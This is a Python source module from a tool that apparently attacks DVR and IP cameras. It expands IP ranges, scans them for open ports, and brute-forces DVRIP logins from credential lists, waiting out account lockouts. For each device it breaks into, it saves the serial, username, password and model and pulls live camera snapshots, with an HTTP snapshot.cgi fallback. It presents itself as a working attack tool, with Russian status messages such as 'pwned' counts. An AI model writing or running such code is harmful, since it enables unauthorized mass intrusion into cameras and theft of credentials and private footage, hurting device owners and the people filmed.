import socket
import threading
import time

from . import config, dvrip, httpc, ui
from .store import Store
from .xmlgen import XMLWriter

def expand(spec: str) -> list[str]:
    spec = spec.strip()
    if not spec:
        return []
    try:
        socket.inet_aton(spec)
        return [spec]
    except OSError:
        pass
    if "/" in spec:
        return _cidr(spec)
    if "-" in spec:
        left, _, right = spec.partition("-")
        return _range(left.strip(), right.strip())
    return []

def _cidr(spec: str) -> list[str]:
    host, _, bits = spec.partition("/")
    try:
        prefix = int(bits)
        base = int.from_bytes(socket.inet_aton(host), "big")
    except (ValueError, OSError):
        return []
    prefix = max(8, min(32, prefix))
    mask = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
    start = base & mask
    count = 1 << (32 - prefix)
    count = min(count, 1 << 20)
    return [socket.inet_ntoa((start + i).to_bytes(4, "big")) for i in range(count)]

def _range(left: str, right: str) -> list[str]:
    try:
        start = int.from_bytes(socket.inet_aton(left), "big")
    except OSError:
        return []
    try:
        end = int.from_bytes(socket.inet_aton(right), "big")
    except OSError:
        if not right.isdigit() or int(right) > 255:
            return []
        end = (start & 0xFFFFFF00) | int(right)
    if end < start or end - start > 1 << 20:
        return []
    return [socket.inet_ntoa(i.to_bytes(4, "big")) for i in range(start, end + 1)]

def load_targets(path: str) -> list[str]:
    out, seen = [], set()
    with open(path, encoding="utf-8") as fh:
        for raw in fh:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            if "tcp" in line:
                for token in line.split():
                    try:
                        socket.inet_aton(token)
                    except OSError:
                        continue
                    if token not in seen:
                        seen.add(token)
                        out.append(token)
                    break
                continue
            for host in expand(line):
                if host not in seen:
                    seen.add(host)
                    out.append(host)
    return out

def scan(hosts, ports, workers: int, timeout: float, stop, found, tick=None) -> None:
    queue = [(host, port) for port in ports for host in hosts]
    total = len(queue)
    lock = threading.Lock()
    index = {"i": 0, "done": 0}

    def loop():
        while not stop.is_set():
            with lock:
                if index["i"] >= total:
                    return
                host, port = queue[index["i"]]
                index["i"] += 1
            try:
                sock = socket.create_connection((host, port), timeout)
                sock.close()
            except OSError:
                pass
            else:
                found((host, port))
            with lock:
                index["done"] += 1
                if tick and index["done"] % 20 == 0:
                    tick(index["done"], total)

    threads = [threading.Thread(target=loop, daemon=True) for _ in range(max(1, workers))]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

def brute_one(addr, combos, timeout: float, stop, wait_lock: bool = True, max_blocks: int = 2):
    host, port = addr
    skipped: set[str] = set()
    waits: dict[str, int] = {}

    for login, password in combos:
        if stop.is_set():
            return None
        if login in skipped:
            continue
        time.sleep(config.BRUTE_COOLDOWN)
        try:
            client = dvrip.connect(host, port, timeout)
        except OSError:
            return None
        try:
            client.login(login, password)
        except dvrip.Locked as exc:
            client.close()
            count = waits.get(login, 0) + 1
            waits[login] = count
            if wait_lock and count <= max_blocks and 0 < exc.seconds <= 600:
                left = exc.seconds + 1
                while left > 0 and not stop.is_set():
                    time.sleep(min(1.0, left))
                    left -= 1
                continue
            skipped.add(login)
            continue
        except dvrip.LoginFailed:
            client.close()
            continue
        except (OSError, ConnectionError):
            client.close()
            return None
        client.info()
        return client

    if waits and not skipped:
        return ("locked", min(300, max(waits.values())))
    return None

def run(opts) -> None:
    stop = threading.Event()
    store = Store(opts["out"], opts["resume"])
    xml = XMLWriter(opts["out"] + "/xml") if opts["xml"] else None

    target = opts["targets"]
    hosts = list(target) if isinstance(target, (list, tuple)) else load_targets(target)
    if not hosts:
        ui.err("нет целей")
        return
    ui.say("адресов: %d, портов: %d" % (len(hosts), len(opts["ports"])))

    live = []

    def on_found(addr):
        live.append(addr)

    def on_tick(done, total):
        ui.progress("скан %d/%d, открыто %d" % (done, total, len(live)))

    ui.say("сканирую...")
    scanner = threading.Thread(
        target=scan,
        args=(hosts, opts["ports"], opts["scan_workers"], opts["timeout"], stop, on_found, on_tick),
        daemon=True,
    )
    scanner.start()
    try:
        ui.wait_threads([scanner], stop, lambda alive, text: None)
    except KeyboardInterrupt:
        stop.set()
        scanner.join(2)
        ui.say()
        ui.warn("скан прерван")
        store.close()
        return
    ui.wait_threads([scanner], None)
    ui.say()
    ui.ok("открытых портов: %d" % len(live))

    if not live:
        store.close()
        return

    lock = threading.Lock()
    state = {"done": 0, "pwned": 0}
    queue = list(live)
    index = {"i": 0}
    started = time.monotonic()

    def next_item():
        with lock:
            while index["i"] < len(queue):
                item = queue[index["i"]]
                index["i"] += 1
                key = "%s:%d" % item
                if opts["resume"] and store.done(key):
                    state["done"] += 1
                    continue
                return item
            return None

    def loop():
        while not stop.is_set():
            addr = next_item()
            if addr is None:
                return
            host, port = addr
            ui.status("%s:%d: перебор %d пар" % (host, port, len(opts["combos"])))
            result = brute_one(addr, opts["combos"], opts["timeout"], stop)
            ui.status("")
            with lock:
                state["done"] += 1
                if isinstance(result, dvrip.Client):
                    state["pwned"] += 1
                rate = state["done"] / max(0.001, time.monotonic() - started)
                ui.progress("[%d/%d] найдено %d  %.1f/с   %s:%d" %
                            (state["done"], len(queue), state["pwned"], rate, host, port))
            store.mark("%s:%d" % addr)

            if not isinstance(result, dvrip.Client):
                if isinstance(result, tuple):
                    ui.step("%s:%d — аккаунт заблокирован%s"
                            % (host, port, " на %s с" % result[1] if result[1] else ""))
                continue

            client = result
            try:
                store.save(client.serial, host, client.user, client.password,
                           client.model, client.channels, "asleep:%d" % port)
                if xml and client.serial:
                    xml.add(client.serial, client.user, client.password)
                if opts["snaps"]:
                    limit = client.channels if opts["all"] else 1
                    for channel in range(1, limit + 1):
                        data = b""
                        try:
                            data = client.snapshot(channel, opts["timeout"] + 2)
                        except Exception:
                            data = b""
                        if len(data) < dvrip.MIN_JPEG:
                            for web_port in (80, 8080):
                                try:
                                    web = httpc.Client(lambda: socket.create_connection(
                                        (host, web_port), opts["timeout"]), client.user,
                                        client.password, opts["timeout"])
                                    resp = web.do_auth(
                                        "GET", "/cgi-bin/snapshot.cgi?channel=%d" % channel)
                                    data = dvrip.extract_jpeg(resp.body)
                                except OSError:
                                    data = b""
                                if len(data) >= dvrip.MIN_JPEG:
                                    break
                        if len(data) >= dvrip.MIN_JPEG:
                            store.save_snap(client.serial, client.user, client.password,
                                            client.model, channel, data)
            finally:
                client.close()

    threads = [threading.Thread(target=loop, daemon=True) for _ in range(opts["threads"])]
    for thread in threads:
        thread.start()
    try:
        ui.wait_threads(threads, stop, lambda alive, text: ui.progress(
            "%s   [потоков %d, готово %d, найдено %d]"
            % (text or "работаю", alive, state["done"], state["pwned"])))
    except KeyboardInterrupt:
        stop.set()
        ui.say()
        ui.warn("остановлено, ведомость сохранена")
    ui.say()
    ui.ok("готово: обработано %d, найдено %d" % (state["done"], state["pwned"]))
    store.close()
